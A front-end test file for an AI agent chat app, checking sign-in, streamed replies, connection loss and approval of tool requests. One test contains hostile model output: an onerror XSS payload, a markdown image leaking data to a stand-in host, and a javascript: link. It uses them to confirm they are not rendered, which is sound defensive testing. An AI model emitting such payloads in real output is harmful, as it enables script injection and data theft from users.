import { cleanup, fireEvent, render, screen, waitFor } from '@testing-library/react';
import { afterEach, beforeEach, describe, expect, it, vi } from 'vitest';
import { App } from '../src/App.tsx';
import type { Approval, StreamEvent } from '../src/types/api.ts';

const session = {
  id: 's1',
  title: 'Trip',
  createdAt: '2027-01-01T00:00:00.000Z',
  updatedAt: '2027-01-01T00:00:00.000Z',
  status: 'idle',
};
const approval: Approval = {
  id: 'a1',
  sessionId: 's1',
  tool: 'request_network_access',
  action: 'Connect to api.example.com',
  reason: 'Weather',
  risk: 'medium',
  status: 'pending',
  createdAt: session.createdAt,
  decidedAt: null,
};

class FakeEventSource extends EventTarget {
  static readonly CLOSED = 2;
  static last: FakeEventSource;
  readyState = 1;
  onerror: ((event: Event) => void) | null = null;
  readonly url: string;
  constructor(url: string) {
    super();
    this.url = url;
    FakeEventSource.last = this;
  }
  emit(event: StreamEvent) {
    this.dispatchEvent(new MessageEvent(event.type, { data: JSON.stringify(event) }));
  }
  close() {
    this.readyState = 2;
  }
}

let isSignedIn: boolean;
let calls: { method: string; path: string; body: unknown }[];

beforeEach(() => {
  isSignedIn = true;
  calls = [];
  vi.stubGlobal('EventSource', FakeEventSource);
  vi.stubGlobal('matchMedia', () => ({ matches: false }));
  vi.stubGlobal('fetch', async (url: string, init: RequestInit = {}) => {
    const path = url.replace('/api/v1', '');
    const method = init.method ?? 'GET';
    const body = init.body ? JSON.parse(init.body as string) : undefined;
    calls.push({ method, path, body });
    if (path === '/auth/login') isSignedIn = body.token === 'right';
    if (!isSignedIn) {
      return Response.json({ error: { code: 'unauthorized', message: 'No.' } }, { status: 401 });
    }
    const answers: Record<string, unknown> = {
      '/sessions': { sessions: [session] },
      '/approvals': { approvals: [approval] },
      '/files': { files: [] },
    };
    return Response.json(answers[path] ?? {});
  });
});
afterEach(() => {
  cleanup();
  vi.unstubAllGlobals();
});

const openChat = async () => {
  render(<App />);
  await screen.findByLabelText('Message');
  const source = FakeEventSource.last;
  source.emit({ type: 'session.snapshot', status: 'idle', messages: [], partial: null });
  return source;
};

describe('app', () => {
  it('asks for the token, and keeps it out of web storage', async () => {
    isSignedIn = false;
    render(<App />);
    const field = await screen.findByLabelText('Access token');
    fireEvent.change(field, { target: { value: 'wrong' } });
    fireEvent.click(screen.getByText('Sign in'));
    expect((await screen.findByRole('alert')).textContent).toContain('No.');
    fireEvent.change(field, { target: { value: 'right' } });
    fireEvent.click(screen.getByText('Sign in'));
    await screen.findByLabelText('Message');
    expect(localStorage.length + sessionStorage.length).toBe(0);
  });

  it('sends a message and shows the streamed answer', async () => {
    const source = await openChat();
    fireEvent.change(screen.getByLabelText('Message'), { target: { value: 'Hi' } });
    await waitFor(() => expect(screen.getByText('Send')).toHaveProperty('disabled', false));
    fireEvent.click(screen.getByText('Send'));
    await waitFor(() =>
      expect(calls).toContainEqual({
        method: 'POST',
        path: '/sessions/s1/messages',
        body: { text: 'Hi', fileIds: [] },
      }),
    );
    source.emit({ type: 'agent.status', status: 'running' });
    source.emit({ type: 'message.started', messageId: 'm' });
    source.emit({ type: 'message.delta', messageId: 'm', delta: 'Hello **you**' });
    expect((await screen.findByText('you')).tagName).toBe('STRONG');
    fireEvent.click(screen.getByText('Stop'));
    await waitFor(() => expect(calls.at(-1)!.path).toBe('/sessions/s1/abort'));
  });

  it('renders neither HTML, images nor script links from the model', async () => {
    const source = await openChat();
    const text =
      '<img src=x onerror=alert(1)> ![x](https://evil.test/?d=1) [go](javascript:alert(1))';
    source.emit({
      type: 'message.completed',
      message: { id: 'm', role: 'assistant', text, attachments: [], createdAt: session.createdAt },
    });
    const link = await screen.findByText('go');
    expect(link.getAttribute('href') ?? '').not.toContain('javascript');
    expect(document.querySelector('.message img')).toBeNull();
  });

  it('reports a lost connection', async () => {
    const source = await openChat();
    source.onerror?.(new Event('error'));
    expect(await screen.findByText(/Connection lost/)).toBeTruthy();
    expect(screen.getByText('Send')).toHaveProperty('disabled', true);
  });

  it('explains and decides an approval', async () => {
    await openChat();
    fireEvent.click(await screen.findByText('Approvals (1)'));
    expect(screen.getByText(/Risk: medium/)).toBeTruthy();
    expect(screen.getByText(/The assistant says: “Weather”/)).toBeTruthy();
    fireEvent.click(screen.getByText('Approve'));
    await waitFor(() =>
      expect(calls).toContainEqual({
        method: 'POST',
        path: '/approvals/a1/decision',
        body: { decision: 'approve' },
      }),
    );
  });
});
